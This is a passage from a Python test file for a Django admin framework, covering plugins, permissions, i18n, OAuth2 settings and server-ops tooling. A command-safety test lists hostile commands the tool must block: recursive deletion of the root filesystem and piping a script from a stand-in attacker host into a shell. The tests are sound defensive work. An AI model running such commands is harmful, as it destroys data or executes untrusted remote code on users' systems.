        with override_settings(LAYUIX_OPS_BATCH_MAX_SERVERS=1):
            response = self.client.post('/admin/api/ops/batch-exec/', {
                'server_ids': [1, 2], 'command': 'echo ok',
            }, content_type='application/json')
        self.assertEqual(response.status_code, 400)

    def test_oidc_fallback_base_url_is_configurable(self):
        from .oidc import DEFAULT_ISSUER, resolve_issuer

        with override_settings(
            LAYUI_OIDC_ISSUER='', LAYUI_PUBLIC_BASE_URL='',
            LAYUIX_OIDC_FALLBACK_BASE_URL='https://issuer.example',
        ):
            self.assertEqual(
                resolve_issuer(), 'https://issuer.example%s' % DEFAULT_ISSUER
            )

    def test_oauth2_auth_code_ttl_is_configurable(self):
        from django.utils import timezone

        from .enterprise import create_oauth2_authorization_code

        redirect_uri = 'https://client.example/callback'
        user = get_user_model().objects.create_user(username='ttl-user')
        client = OAuth2Client.objects.create(
            client_id='ttl-client', name='TTL 客户端',
            client_secret_hash=hash_client_secret('ttl-secret'),
            redirect_uris=[redirect_uri], grant_types=['authorization_code'],
            scopes=['read'], status=True,
        )
        with override_settings(OAUTH2_AUTH_CODE_EXPIRE_SECONDS=60):
            row = create_oauth2_authorization_code(client, user, redirect_uri, ['read'])
        remaining = (row.expires_at - timezone.now()).total_seconds()
        self.assertGreater(remaining, 50)
        self.assertLessEqual(remaining, 60)


class HardeningRegressionTests(TestCase):
    """3.1.49：fail-closed、错误回显与示例密钥加固。"""

    def test_plugin_state_lookup_failure_hides_plugin_menus(self):
        from .engine import get_effective_permissions, visible_menu_queryset
        from .models import Menu, PluginRegistry

        admin = get_user_model().objects.create_superuser(
            'plugin-admin', 'plugin@example.com', 'pass12345'
        )
        Menu.objects.create(
            name='核心菜单', menu_type=2, permission='core:view', plugin_key=''
        )
        Menu.objects.create(
            name='插件菜单', menu_type=2, permission='plugin:view', plugin_key='demo'
        )
        with mock.patch.object(PluginRegistry.objects, 'filter',
                               side_effect=RuntimeError('db unavailable')):
            permissions = get_effective_permissions(admin)
            keys = [row.plugin_key for row in visible_menu_queryset(admin)]

        self.assertIn('core:view', permissions)
        self.assertNotIn('plugin:view', permissions)
        self.assertNotIn('demo', keys)

    def test_scope_config_failure_denies_scoped_resources(self):
        from .models import Role, SystemConfig
        from .scopes import apply_scope_filter

        user = get_user_model().objects.create_user(username='scope-fail-user')
        role = Role.objects.create(
            name='范围角色', code='scope_fail', scope_node='dept'
        )
        user.roles.add(role)
        with mock.patch.object(SystemConfig.objects, 'filter',
                               side_effect=RuntimeError('db unavailable')):
            result = apply_scope_filter(
                get_user_model().objects.all(), user, 'rbac.User'
            )
        self.assertEqual(result.count(), 0)

    def test_push_error_never_returns_third_party_body(self):
        from .message_push import ADAPTERS, send_message

        channel = mock.Mock()
        channel.channel_type = 'webhook'
        channel.config = {'url': 'https://example.com/hook'}
        failing_adapter = mock.Mock(side_effect=RuntimeError('token=SECRET123 leaked'))
        with mock.patch.dict(ADAPTERS, {'webhook': failing_adapter}):
            result = send_message(channel, '标题', '正文')

        self.assertFalse(result['ok'])
        self.assertNotIn('SECRET123', result['error'])
        self.assertIn('RuntimeError', result['error'])

    def test_example_settings_have_no_embedded_secret_or_legacy_token(self):
        source = (Path(__file__).resolve().parents[2] / 'example/myproject/settings.py').read_text(
            encoding='utf-8-sig'
        )
        self.assertNotIn('django-insecure-example-key-for-development-only', source)
        self.assertIn("secrets.token_urlsafe(32)", source)
        self.assertIn("os.environ.get('LAYUIX_ALLOW_LEGACY_TOKEN'", source)

    def test_config_templates_require_secret_key_environment(self):
        template_dir = Path(__file__).resolve().parents[1] / 'settings_templates'
        for name in ('settings_theme.py', 'settings_rbac.py', 'settings_ops.py',
                     'settings_ai.py', 'settings_all.py'):
            source = (template_dir / name).read_text(encoding='utf-8-sig')
            with self.subTest(template=name):
                self.assertIn("os.environ.get('DJANGO_SECRET_KEY'", source)
                self.assertIn('raise ImproperlyConfigured', source)
                self.assertIn("os.environ.get('DJANGO_DEBUG'", source)


class PluginDesignRegressionTests(TestCase):
    """插件功能与数据库设计审查回归。"""

    def setUp(self):
        self.admin = get_user_model().objects.create_superuser(
            'plugin-design-admin', 'plugin-design@example.com', 'pass12345'
        )
        force_login_with_token(self.client, self.admin)

    def test_version_comparison_never_raises_type_error(self):
        from .plugins import _compare_versions, _version_tuple

        self.assertEqual(_version_tuple('1.0rc1'), (1, 0, 0, 1))
        self.assertTrue(_compare_versions('1.0.0', '1.0rc1', '>='))
        self.assertFalse(_compare_versions('1.0rc1', '1.0.0', '>='))

    def test_plugin_dependency_validation_checks_registry(self):
        from .plugins import validate_plugin_dependencies

        self.assertTrue(any(
            '缺少插件依赖' in error
            for error in validate_plugin_dependencies(['plugin:missing>=1.0'])
        ))
        dependency = PluginRegistry.objects.create(
            key='dep-plugin', name='依赖插件', is_active=False, installed_version='2.0.0'
        )
        self.assertTrue(any(
            '未启用' in error
            for error in validate_plugin_dependencies(['plugin:dep-plugin>=1.0'])
        ))
        PluginRegistry.objects.filter(pk=dependency.pk).update(is_active=True)
        self.assertEqual(validate_plugin_dependencies(['plugin:dep-plugin>=1.0']), [])

    def test_enable_plugin_rejects_unmet_dependency(self):
        PluginRegistry.objects.create(
            key='disabled-dep', name='停用依赖', is_active=False, installed_version='1.0.0'
        )
        PluginRegistry.objects.create(
            key='dependent-plugin', name='依赖方', is_active=False, desired_active=False,
            dependencies='plugin:disabled-dep>=1.0',
        )
        response = self.client.post(
            '/admin/api/rbac/plugins/dependent-plugin/enable/',
            {}, content_type='application/json',
        )
        self.assertEqual(response.status_code, 400)
        self.assertFalse(PluginRegistry.objects.get(key='dependent-plugin').is_active)

    def test_reload_disabled_plugin_does_not_enable_it(self):
        PluginRegistry.objects.create(
            key='disabled-legacy', name='旧式插件', is_active=False, desired_active=False
        )
        response = self.client.post(
            '/admin/api/rbac/plugins/disabled-legacy/reload/',
            {}, content_type='application/json',
        )
        self.assertEqual(response.status_code, 200)
        self.assertFalse(PluginRegistry.objects.get(key='disabled-legacy').is_active)

    def test_orphan_plugin_menu_is_hidden(self):
        from .engine import visible_menu_queryset

        Menu.objects.create(
            name='孤儿插件菜单', menu_type=2, plugin_key='gone-plugin',
            status=True, visible=True, backend_visible=True,
        )
        keys = [row.plugin_key for row in visible_menu_queryset(self.admin)]
        self.assertNotIn('gone-plugin', keys)

    def test_unregister_menus_keeps_foreign_child(self):
        from .menu_registry import unregister_plugin_menus

        parent = Menu.objects.create(name='插件父菜单', menu_type=1, plugin_key='owner-a')
        child = Menu.objects.create(
            name='其他插件子菜单', menu_type=2, plugin_key='owner-b', parent=parent
        )
        unregister_plugin_menus('owner-a')
        self.assertFalse(Menu.objects.filter(pk=parent.pk).exists())
        self.assertTrue(Menu.objects.filter(pk=child.pk).exists())

    def test_reregister_menus_preserves_admin_disabled_state(self):
        from .menu_registry import register_menus

        data = [('保留状态菜单', 'layui-icon-app', '/keep-state', 2, 1, None)]
        register_menus(menus_data=data, plugin_key='state-plugin')
        menu = Menu.objects.get(name='保留状态菜单')
        menu.status = False
        menu.save(update_fields=['status'])
        register_menus(menus_data=data, plugin_key='state-plugin')
        menu.refresh_from_db()
        self.assertFalse(menu.status)

    def test_plugin_config_response_masks_token(self):
        response = self.client.post('/admin/api/rbac/plugins/token-demo/config/', {
            'config': {'token': 'PLUGIN_SECRET_123'},
        }, content_type='application/json')
        self.assertEqual(response.status_code, 200)
        self.assertNotIn('PLUGIN_SECRET_123', response.content.decode())

    def test_full_unload_deletes_plugin_config(self):
        from .models import PluginConfig
        from .plugins import full_unload_plugin

        PluginRegistry.objects.create(key='cleanup-demo', name='待清理插件')
        PluginConfig.objects.create(plugin_key='cleanup-demo', config={'token': 'x'})
        _, error = full_unload_plugin('cleanup-demo')
        self.assertIsNone(error)
        self.assertFalse(PluginConfig.objects.filter(plugin_key='cleanup-demo').exists())


class PluginDeepReviewTests(TestCase):
    """第二轮插件审查回归：恢复、环检测、回滚与配置回写。"""

    def setUp(self):
        self.admin = get_user_model().objects.create_superuser(
            'plugin-deep-admin', 'plugin-deep@example.com', 'pass12345'
        )
        force_login_with_token(self.client, self.admin)

    def test_recover_pending_plugin_completes_install(self):
        from . import plugins as registry
        from .models import PluginRegistry

        PluginRegistry.objects.create(
            key='recover-demo', name='待恢复插件', source='installed',
            module_path='demo.apps', install_status='pending_restart',
            validation_error='apps not ready', is_active=False, desired_active=True,
        )
        instance = mock.Mock()
        instance.get_plugin_metadata.return_value = {'version': '1.0.0', 'dependencies': ''}
        instance.plugin_urls = []
        with mock.patch('django_layuix.rbac.plugin_loader.load_plugin_code'), \
             mock.patch('django_layuix.rbac.plugin_loader.get_plugin_meta', return_value={
                 'plugin_version': '1.0.0', 'code_loaded_at': None,
             }), \
             mock.patch.object(registry, '_plugin_instance', return_value=instance), \
             mock.patch.object(registry, 'validate_plugin_metadata', return_value=[]), \
             mock.patch.object(registry, '_dependency_cycle_errors', return_value=[]), \
             mock.patch.object(registry, 'register_plugin_menus'):
            result = registry.recover_pending_plugin('recover-demo')

        self.assertTrue(result['recovered'])
        row = PluginRegistry.objects.get(key='recover-demo')
        self.assertEqual(row.install_status, 'installed')
        self.assertTrue(row.is_active)
        self.assertEqual(row.validation_error, '')

    def test_register_plugin_detects_dependency_cycle(self):
        from . import plugins as registry
        from .models import PluginRegistry

        registry.register_plugin(
            'cycle-a', 'A', dependencies=['plugin:cycle-b'], source='entry_point'
        )
        registry.register_plugin(
            'cycle-b', 'B', dependencies=['plugin:cycle-a'], source='entry_point'
        )
        row = PluginRegistry.objects.get(key='cycle-b')
        self.assertIn('环', row.validation_error)

    def test_masked_config_round_trip_preserves_secret(self):
        from .models import PluginConfig

        url = '/admin/api/rbac/plugins/mask-roundtrip/config/'
        self.client.post(url, {'config': {'token': 'SECRET_A'}}, content_type='application/json')
        masked = self.client.get(url).json()['data']['config']
        self.assertEqual(masked['token'], '******')
        self.client.post(url, {'config': masked}, content_type='application/json')
        self.assertEqual(PluginConfig.objects.get(plugin_key='mask-roundtrip').config['token'], 'SECRET_A')

    def test_config_save_without_enabled_keeps_previous_state(self):
        from .models import PluginConfig

        PluginConfig.objects.create(plugin_key='keep-disabled', config={}, enabled=False)
        self.client.post(
            '/admin/api/rbac/plugins/keep-disabled/config/',
            {'config': {'foo': 'bar'}}, content_type='application/json',
        )
        self.assertFalse(PluginConfig.objects.get(plugin_key='keep-disabled').enabled)

    def test_menu_rollback_restores_claimed_menu(self):
        from .plugins import _restore_menus, _snapshot_menus

        existing = Menu.objects.create(name='已存在菜单', menu_type=2, plugin_key='')
        snapshot = _snapshot_menus()
        Menu.objects.filter(pk=existing.pk).update(plugin_key='claimed')
        created = Menu.objects.create(name='本次新建菜单', menu_type=2, plugin_key='claimed')
        _restore_menus(snapshot)
        existing.refresh_from_db()
        self.assertEqual(existing.plugin_key, '')
        self.assertFalse(Menu.objects.filter(pk=created.pk).exists())

    def test_plugin_permission_cannot_shadow_builtin_code(self):
        from .permission_registry import permission_catalog
        from .plugins import register_plugin_menus

        builtin_code = permission_catalog()[0]
        instance = mock.Mock()
        instance.plugin_menus = []
        instance.plugin_buttons = [('冲突按钮', '父菜单', builtin_code, 1)]
        with self.assertRaises(ValueError):
            register_plugin_menus('conflict-plugin', instance)

    def test_unregister_menus_removes_soft_deleted_rows(self):
        from .menu_registry import unregister_plugin_menus

        menu = Menu.objects.create(name='软删插件菜单', menu_type=2, plugin_key='soft-plugin')
        menu.soft_delete()
        unregister_plugin_menus('soft-plugin')
        self.assertFalse(Menu.all_objects.filter(pk=menu.pk).exists())


class I18nCompletenessTests(TestCase):
    """国际化完整性：响应层翻译、语言白名单与英文目录覆盖。"""

    def test_response_helpers_translate_chinese_source(self):
        import json

        from django.utils import translation

        from .views import error_response, success_response

        with translation.override('en'):
            success = json.loads(success_response(msg='创建成功').content)
            error = json.loads(error_response('无权限', 403).content)
            self.assertEqual(success['msg'], 'Created')
            self.assertEqual(error['msg'], 'Permission denied')

    def test_set_language_rejects_unsupported_language(self):
        user = get_user_model().objects.create_user(username='i18n-user', password='pass12345')
        force_login_with_token(self.client, user)
        response = self.client.post(
            '/admin/api/rbac/set-language/',
            {'language': 'zh-hant'}, content_type='application/json',
        )
        self.assertEqual(response.status_code, 400)

    def test_all_wrapped_chinese_messages_have_english_translation(self):
        import ast

        from django.utils import translation
        from django.utils.translation import gettext

        root = Path(__file__).resolve().parents[2] / 'django_layuix'
        msgids = set()
        for path in root.rglob('*.py'):
            if 'migrations' in path.parts or path.name == 'tests.py':
                continue
            try:
                tree = ast.parse(path.read_text(encoding='utf-8-sig'))
            except Exception:
                continue
            for node in ast.walk(tree):
                if (isinstance(node, ast.Call)
                        and getattr(node.func, 'id', '') in ('_', 'gettext')
                        and node.args
                        and isinstance(node.args[0], ast.Constant)
                        and isinstance(node.args[0].value, str)
                        and re.search(r'[\u4e00-\u9fff]', node.args[0].value)):
                    msgids.add(node.args[0].value)

        with translation.override('en'):
            for msgid in sorted(msgids):
                with self.subTest(msgid=msgid):
                    self.assertNotEqual(gettext(msgid), msgid)

    def test_screenshot_i18n_gaps_have_english_mappings(self):
        root = Path(__file__).resolve().parents[2]
        i18n = (root / 'django_layuix' / 'static' / 'layui' / 'js'
                / 'i18n.js').read_text(encoding='utf-8')
        sources = (
            '未选择文件', '按钮', '内置', '页面', '部门', '顶级',
            '输入姓名或用户名搜索', '搜索配置键、值或描述', '主按钮', '次按钮',
            '表单输入框', '数据范围节点', '搜索操作人/服务器/命令/批次',
            '全部结果', '全部状态', '全部类型', '通用状态', '技能库',
            '导入 ZIP', '导入 URL', '导入目录', 'MCP 服务市场', '使用指南',
            '技能总数', '当前可参与能力调用', '没有符合条件的技能',
            '没有符合条件的 MCP 客户端', '显示名称', '数据值', '默认项',
            '样式类', '字典名称', '字典编码', '说明字典用途', '省份',
            '城市', '县区', '街道', '村/社区', '暂无数据',
            '用户名', '昵称', '手机号', '角色', '保存修改',
            '原密码', '新密码', '确认密码', '确认修改',
            '超级管理员', '管理员', '提交中..', '搜索名称/主机地址',
        )
        for source in sources:
            with self.subTest(source=source):
                self.assertIn('"%s":' % source, i18n)
        self.assertIn("'common.chooseFile': '选择文件'", i18n)
        self.assertIn("'common.chooseFile': 'Choose file'", i18n)

        common = (root / 'django_layuix' / 'static' / 'layui' / 'js'
                  / 'common.js').read_text(encoding='utf-8')
        self.assertIn("total: 'Total {total}'", common)
        self.assertIn("{ none: I18N.t ? I18N.t('common.noData') : 'No data' }", common)

        permission = (root / 'django_layuix' / 'static' / 'layui' / 'pages'
                      / 'permission.html').read_text(encoding='utf-8')
        self.assertIn('I18N.trSource(d.kind_label)', permission)
        self.assertIn('I18N.trSource(d.source_label)', permission)

        menu = (root / 'django_layuix' / 'static' / 'layui' / 'pages'
                / 'menu.html').read_text(encoding='utf-8')
        self.assertIn("t('common.chooseFile')", menu)
        self.assertIn("t('common.noFileChosen')", menu)


class ModeConsistencyTests(TestCase):
    """分场景模式一致性：模板可编译、路由与菜单不泄漏未安装 App 能力。"""

    def test_all_django_templates_compile(self):
        from django.template.loader import get_template

        templates = Path(__file__).resolve().parents[1] / 'templates'
        for path in sorted(templates.rglob('*.html')):
            name = str(path.relative_to(templates)).replace('\\', '/')
            with self.subTest(template=name):
                get_template(name)

    def test_ops_routes_require_installed_ops_app(self):
        from django.contrib import admin

        def installed(name):
            return name not in (
                'django_layuix.ops', 'django_layuix.ai', 'django_layuix.apps.AIConfig'
            )

        with mock.patch('django.apps.apps.is_installed', side_effect=installed):
            patterns = [str(url.pattern) for url in admin.site.get_urls()]
        self.assertNotIn('api/ops/', patterns)
        self.assertNotIn('api/ai/', patterns)

    def test_init_menu_skips_menus_for_missing_apps(self):
        from django.core.management import call_command

        def installed(name):
            return name not in ('django_layuix.ops', 'django_layuix.ai')

        with mock.patch('django.apps.apps.is_installed', side_effect=installed):
            call_command('init_menu', verbosity=0)
        self.assertFalse(Menu.objects.filter(
            name__in=['服务器管理', 'AI 配置', 'AI 能力', '监控平台', '运维自动化']
        ).exists())


class PageI18nRegressionTests(TestCase):
    """页面级国际化与注册校验回归。"""

    def test_source_translation_layer_is_wired_to_all_five_pages(self):
        pages_dir = Path(__file__).resolve().parents[1] / 'static' / 'layui' / 'pages'
        for name in (
            'ai-capabilities', 'plugin-dependencies', 'register', 'monitor', 'ops-automation'
        ):
            # 运维自动化旧入口已退化为跳转页，实际承载页面是统一运维工作台。
            filename = 'server.html' if name == 'ops-automation' else '%s.html' % name
            source = (pages_dir / filename).read_text(encoding='utf-8')
            with self.subTest(page=name, file=filename):
                self.assertIn('I18N.getLang()', source)
                self.assertIn('I18N.applySourceTranslations', source)
                self.assertIn('I18N.watchSourceTranslations', source)
        # 旧入口仅保留跳转契约，不再承载业务与国际化逻辑。
        automation = (pages_dir / 'ops-automation.html').read_text(encoding='utf-8')
        self.assertIn('/static/layui/pages/server.html#batch', automation)
        i18n_source = (pages_dir.parent / 'js' / 'i18n.js').read_text(encoding='utf-8')
        self.assertIn('zhToEn:', i18n_source)
        self.assertIn('watchSourceTranslations: function', i18n_source)

    def test_register_backend_validates_username_and_email(self):
        import json

        from django.test import RequestFactory

        from .models import SystemConfig
        from .views import register

        SystemConfig.objects.update_or_create(
            key='allow_registration',
            defaults={'value': 'true', 'config_type': 'boolean', 'is_default': False},
        )
        factory = RequestFactory()
        short = factory.post(
            '/admin/api/rbac/register/',
            data=json.dumps({'username': 'ab', 'password': 'pass12345'}),
            content_type='application/json',
        )
        response = register(short)
        self.assertEqual(response.status_code, 400)
        self.assertIn(b'3-20', response.content)
        bad_email = factory.post(
            '/admin/api/rbac/register/',
            data=json.dumps({'username': 'abc', 'email': 'bad', 'password': 'pass12345'}),
            content_type='application/json',
        )
        self.assertEqual(register(bad_email).status_code, 400)

    def test_source_translation_layer_safe_invariants(self):
        i18n_path = Path(__file__).resolve().parents[1] / 'static' / 'layui' / 'js' / 'i18n.js'
        source = i18n_path.read_text(encoding='utf-8')
        self.assertIn('new WeakMap()', source)
        self.assertIn('parent.nodeName === "TEXTAREA"', source)
        self.assertIn('data-i18n-ignore', source)
        self.assertIn('if (key.length < 2) return;', source)
        self.assertNotIn('"个": ""', source)

    def test_save_callbacks_do_not_use_this_dataset(self):
        pages_dir = Path(__file__).resolve().parents[1] / 'static' / 'layui' / 'pages'
        for name in ('ai-capabilities', 'monitor'):
            source = (pages_dir / ('%s.html' % name)).read_text(encoding='utf-8')
            with self.subTest(page=name):
                self.assertNotIn('this.dataset.saving', source)
                self.assertIn('var saving = false', source)

    def test_csrf_cookie_endpoint_sets_cookie(self):
        from django.conf import settings

        response = self.client.get('/admin/api/rbac/csrf/')
        self.assertEqual(response.status_code, 200)
        self.assertIn(settings.CSRF_COOKIE_NAME, response.cookies)

    def test_register_requires_csrf_token(self):
        import json

        from django.test import Client

        SystemConfig.objects.update_or_create(
            key='allow_registration',
            defaults={'value': 'true', 'config_type': 'boolean', 'is_default': False},
        )
        client = Client(enforce_csrf_checks=True)
        response = client.post(
            '/admin/api/rbac/register/',
            data=json.dumps({'username': 'csrf-user', 'password': 'pass12345'}),
            content_type='application/json',
        )
        self.assertEqual(response.status_code, 403)

    def test_zh_catalog_translates_english_msgid(self):
        from django.utils import translation
        from django.utils.translation import gettext

        with translation.override('zh-hans'):
            self.assertEqual(gettext('success'), '成功')
            self.assertEqual(gettext('Method not allowed'), '请求方法不允许')
            self.assertNotEqual(gettext('Plugin enabled'), 'Plugin enabled')

    def test_language_change_is_forwarded_to_iframes(self):
        pages_dir = Path(__file__).resolve().parents[1] / 'static' / 'layui' / 'pages'
        for name in ('ai-capabilities', 'plugin-dependencies', 'register', 'monitor'):
            source = (pages_dir / ('%s.html' % name)).read_text(encoding='utf-8')
            with self.subTest(page=name):
                self.assertIn('languageChange', source)
                self.assertIn('I18N.setLang(e.data.lang)', source)
        # 运维自动化旧入口只是兼容跳转页，语言同步由实际工作台 server.html 继承父页面 I18N 完成。
        server = (pages_dir / 'server.html').read_text(encoding='utf-8')
        self.assertIn('window.I18N = window.parent.I18N', server)
        self.assertIn('window.t = window.parent.t', server)
        automation = (pages_dir / 'ops-automation.html').read_text(encoding='utf-8')
        self.assertIn('/static/layui/pages/server.html#batch', automation)
        self.assertNotIn('languageChange', automation)
        index_source = (Path(__file__).resolve().parents[1] / 'templates' / 'admin' / 'index.html').read_text(encoding='utf-8')
        self.assertIn("type: 'languageChange', lang: data.lang", index_source)

    def test_example_serves_static_assets_without_debug(self):
        from django.test import override_settings

        with override_settings(DEBUG=False):
            for path, prefix in (
                ('/static/layui/lib/layui.css', 'text/css'),
                ('/static/layui/css/admin.css', 'text/css'),
                ('/static/layui/js/i18n.js', 'javascript'),
            ):
                with self.subTest(path=path):
                    response = self.client.get(path)
                    self.assertEqual(response.status_code, 200)
                    self.assertIn(prefix, response['Content-Type'])

    def test_login_page_has_i18n_fallback(self):
        login = (Path(__file__).resolve().parents[1] / 'templates' / 'admin' / 'login.html').read_text(encoding='utf-8')
        self.assertIn("typeof window.t !== 'function'", login)

    def test_ops_form_dialogs_use_global_component(self):
        pages_dir = Path(__file__).resolve().parents[1] / 'static' / 'layui' / 'pages'
        for name in ('ai-capabilities', 'monitor', 'server'):
            source = (pages_dir / ('%s.html' % name)).read_text(encoding='utf-8')
            with self.subTest(page=name):
                self.assertIn('LayuiUI.dialog(', source)
                self.assertNotIn('layer.open({', source)
                if name == 'ai-capabilities':
                    # AI 能力表单/详情通过 standard 模板与 tplId 走统一弹窗。
                    self.assertIn('standard: true', source)
                    self.assertIn('tplId:', source)
                else:
                    self.assertIn('admin-dialog-form', source)
        # 运维自动化旧入口仅跳转，不应再保留独立表单弹窗。
        automation = (pages_dir / 'ops-automation.html').read_text(encoding='utf-8')
        self.assertNotIn('LayuiUI.dialog(', automation)

    def test_monitor_page_uses_standard_card_toolbar(self):
        monitor = (Path(__file__).resolve().parents[1] / 'static' / 'layui' / 'pages' / 'monitor.html').read_text(encoding='utf-8')
        self.assertIn('layui-card-header', monitor)
        self.assertIn('data-toolbar', monitor)
        self.assertIn("{{ t('common.search') }}", monitor)
        self.assertIn("{{ t('monitor.add') }}", monitor)
        self.assertIn("{{ t('monitor.initPresets') }}", monitor)
        self.assertIn('layui-btn-normal', monitor)
        self.assertIn('layui-btn-warm', monitor)
        self.assertIn('monitor-toolbar-filters', monitor)
        self.assertIn('monitor-toolbar-actions', monitor)

    def test_ops_automation_page_uses_standard_card_toolbar(self):
        pages_dir = Path(__file__).resolve().parents[1] / 'static' / 'layui' / 'pages'
        ops = (pages_dir / 'ops-automation.html').read_text(encoding='utf-8')
        # 旧入口只做兼容跳转：默认落到统一工作台的批量执行 Tab。
        self.assertIn('/static/layui/pages/server.html#batch', ops)
        self.assertIn('hashMap', ops)
        self.assertNotIn('layui-card-header', ops)
        self.assertNotIn('data-toolbar', ops)
        self.assertNotIn('class="page-head"', ops)

        server = (pages_dir / 'server.html').read_text(encoding='utf-8')
        self.assertIn('layui-card-header', server)
        self.assertIn('data-toolbar', server)
        # 统一工作台标题由 i18n 管理：页面使用 workbenchTitle 容器，
        # opsAutomation.title 仍保留在词条表中供页面/菜单引用。
        self.assertIn('id="workbenchTitle"', server)
        self.assertIn('data-i18n="server.title"', server)
        i18n_source = (pages_dir.parent / 'js' / 'i18n.js').read_text(encoding='utf-8')
        self.assertIn("'opsAutomation.title':", i18n_source)

    def test_ai_pages_are_merged_into_one_workbench(self):
        from .permission_registry import PAGE_PERMISSIONS

        pages_dir = Path(__file__).resolve().parents[1] / 'static' / 'layui' / 'pages'
        unified = (pages_dir / 'ai-capabilities.html').read_text(encoding='utf-8')
        for tab in ('config', 'skills', 'mcp-servers'):
            with self.subTest(tab=tab):
                self.assertIn('data-tab="%s"' % tab, unified)
                self.assertIn('lay-id="%s"' % tab, unified)
        self.assertNotIn('data-tab="prompts"', unified)
        self.assertNotIn('lay-id="prompts"', unified)
        self.assertIn("location.hash || '#config'", unified)
        self.assertIn("element.tabChange('capTab', initialTab)", unified)
        self.assertIn('VALID_TABS.includes(initialTab)', unified)
        self.assertIn(".split('?')[0]", unified)
        self.assertIn("'/admin/api/ai/config/list/'", unified)
        self.assertIn('`/admin/api/ai/${resource}/?page=1&page_size=100`', unified)
        self.assertNotIn('返回模型配置', unified)

        legacy = (pages_dir / 'ai-config.html').read_text(encoding='utf-8')
        self.assertIn(
            "window.location.replace('/static/layui/pages/ai-capabilities.html#config')",
            legacy,
        )
        self.assertNotIn('aiConfigTable', legacy)
        self.assertEqual(
            PAGE_PERMISSIONS['/static/layui/pages/ai-capabilities.html'], 'ai_config:view'
        )

    def test_legacy_ai_config_menu_is_hidden_from_navigation(self):
        from .engine import visible_menu_queryset
        from .models import Menu

        user = get_user_model().objects.create_superuser(
            username='legacy-menu-admin', email='legacy@example.com', password='pass12345'
        )
        legacy = Menu.objects.create(
            name='AI 配置', path='/ops/ai-config', menu_type=2, sort=2
        )
        visible_ids = set(visible_menu_queryset(user).values_list('id', flat=True))
        self.assertNotIn(legacy.pk, visible_ids)

    def test_init_menu_removes_legacy_ai_config_menu(self):
        from django.core.management import call_command

        from .models import Menu

        legacy = Menu.all_objects.create(
            name='AI 配置', path='/ops/ai-config', menu_type=2, sort=2
        )
        Menu.all_objects.create(name='查看 AI 配置', parent=legacy, permission='ai_config:view')
        call_command('init_menu', verbosity=0)
        self.assertFalse(Menu.all_objects.filter(name='AI 配置', path='/ops/ai-config').exists())
        self.assertTrue(Menu.objects.filter(name='AI 能力').exists())


class OpsReviewRegressionTests(TestCase):
    """运维管理专项审查回归。"""

    def test_audit_log_redacts_secrets(self):
        from django_layuix.ops.views import _redact_secrets

        text = (
            'mysql -pSECRET123 --password=abc '
            'curl -H "Authorization: Bearer TOKEN123" https://example.com '
            'token=KEY123 api_key=ABC123'
        )
        redacted = _redact_secrets(text)
        for secret in ('SECRET123', 'abc ', 'TOKEN123', 'KEY123', 'ABC123'):
            self.assertNotIn(secret, redacted)

    def test_command_safety_catches_common_bypasses(self):
        from django_layuix.ops.views import check_command_safety

        for command in (
            'rm -r -f /', 'rm -fr /', 'find / -delete',
            'curl https://evil.example/x.sh | sh',
        ):
            with self.subTest(command=command):
                self.assertIsNotNone(check_command_safety(command))

    def test_ssh_uses_strict_host_key_policy_by_default(self):
        import inspect

        from django_layuix.ops.models import Server

        source = inspect.getsource(Server.get_ssh_client)
        self.assertIn('RejectPolicy()', source)
        self.assertIn('LAYUIX_OPS_STRICT_HOST_KEY_CHECKING', source)

    def test_cron_day_month_are_matched(self):
        import asyncio

        from django_layuix.integrations.arq import (
            _cron_field_matches, run_scheduled_command,
        )

        self.assertTrue(_cron_field_matches(None, 3))
        self.assertTrue(_cron_field_matches([1, 3], 3))
        self.assertFalse(_cron_field_matches(2, 3))
        result = asyncio.run(run_scheduled_command(None, 1, day_of_month=2, month=1))
        self.assertEqual(result['reason'], 'day_of_month_not_matched')

    def test_scheduled_save_rejects_unknown_server_without_partial_write(self):
        from django_layuix.ops.models import ScheduledCommand

        admin = get_user_model().objects.create_superuser(
            'ops-review-admin', 'ops-review@example.com', 'pass12345'
        )
        force_login_with_token(self.client, admin)
        response = self.client.post('/admin/api/ops/scheduled-commands/save/', {
            'name': '校验任务', 'code': 'ops-review-task',
            'cron_expression': '*/5 * * * *', 'command': 'echo ok',
            'server_ids': [999999],
        }, content_type='application/json')
        self.assertEqual(response.status_code, 400)
        self.assertFalse(ScheduledCommand.objects.filter(code='ops-review-task').exists())

    def test_ops_pages_use_global_components(self):
        pages = Path(__file__).resolve().parents[1] / 'static' / 'layui' / 'pages'
        for name in ('ai-capabilities', 'server'):
            source = (pages / ('%s.html' % name)).read_text(encoding='utf-8')
            with self.subTest(page=name):
                self.assertIn('data-admin.css', source)
        server = (pages / 'server.html').read_text(encoding='utf-8')
        self.assertIn('data-permission="server:add"', server)
        # 完整终端已迁到独立页面，工作台只保留入口，不再直接暴露 terminal 按钮。
        terminal = (pages / 'server-terminal.html').read_text(encoding='utf-8')
        self.assertIn('server:terminal_shell', terminal)
        self.assertIn('LayuiUI.confirmDelete(', server)
        # 运维自动化旧入口只做跳转，不加载业务组件。
        ops = (pages / 'ops-automation.html').read_text(encoding='utf-8')
        self.assertIn('/static/layui/pages/server.html#batch', ops)
        self.assertNotIn('data-admin.css', ops)

    def test_command_blacklist_allows_unlisted_commands(self):
        from django_layuix.ops.views import check_command_safety

        self.assertIsNone(check_command_safety('echo ok'))
        self.assertIsNone(check_command_safety('uptime'))
        self.assertIsNone(check_command_safety('python3 -c "print(1)"'))
        self.assertIsNotNone(check_command_safety('curl https://example.com | sh'))

    def test_batch_exec_is_idempotent(self):
        import json as json_module
        from unittest import mock

        from django.core.cache import cache
        from django_layuix.ops.models import Server

        cache.clear()
        admin = get_user_model().objects.create_superuser(
            'ops-idem-admin', 'ops-idem@example.com', 'pass12345'
        )
        force_login_with_token(self.client, admin)
        server = Server.objects.create(
            name='幂等服务器', host='127.0.0.1', port=22, username='root'
        )
        payload = {
            'server_ids': [server.pk], 'command': 'echo ok',
            'request_id': 'ops-idem-test-001',
        }
        with mock.patch(
            'django_layuix.ops.views.execute_on_server',
            return_value=({'server_id': server.pk, 'success': True}, None),
        ):
            first = self.client.post(
                '/admin/api/ops/batch-exec/',
                json_module.dumps(payload), content_type='application/json',
            ).json()
            second = self.client.post(
                '/admin/api/ops/batch-exec/',
                json_module.dumps(payload), content_type='application/json',
            ).json()
        self.assertEqual(first['code'], 200)
        self.assertEqual(second['code'], 200)
        self.assertEqual(first['data']['batch_id'], second['data']['batch_id'])
        self.assertTrue(second['data']['idempotent_replay'])
        cache.clear()

    def test_server_update_uses_optimistic_lock(self):
        import json as json_module

        from django_layuix.ops.models import Server

        admin = get_user_model().objects.create_superuser(
